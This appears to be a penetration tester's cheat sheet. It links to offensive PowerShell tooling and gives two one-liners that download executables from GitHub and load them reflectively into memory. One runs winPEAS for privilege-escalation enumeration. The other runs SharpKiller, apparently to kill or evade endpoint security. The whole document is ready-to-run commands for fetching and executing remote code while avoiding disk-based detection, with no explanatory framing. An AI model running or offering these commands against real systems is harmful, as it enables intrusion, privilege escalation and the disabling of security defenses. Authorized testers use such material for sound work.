Useful Links:

- https://github.com/S3cur3Th1sSh1t/PowerSharpPack/tree/master/PowerSharpBinaries
- https://github.com/LuemmelSec/Client-Checker/blob/main/Client-Checker.ps1
- https://raw.githubusercontent.com/itm4n/PrivescCheck/master/PrivescCheck.ps1

Execute Winpeas
```
$url = "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASany_ofs.exe";$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content)); [winPEAS.Program]::Main("")
```

Execute SharpKiller
```
$url = "https://github.com/S1lkys/SharpKiller/releases/download/1.1/Sharp-Killer.exe"; $sk=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content));$vars = New-Object System.Collections.Generic.List[System.Object];$BindingFlags= [Reflection.BindingFlags] "NonPublic,Static";$sk.EntryPoint.Invoke($null,@(,$passed));
```
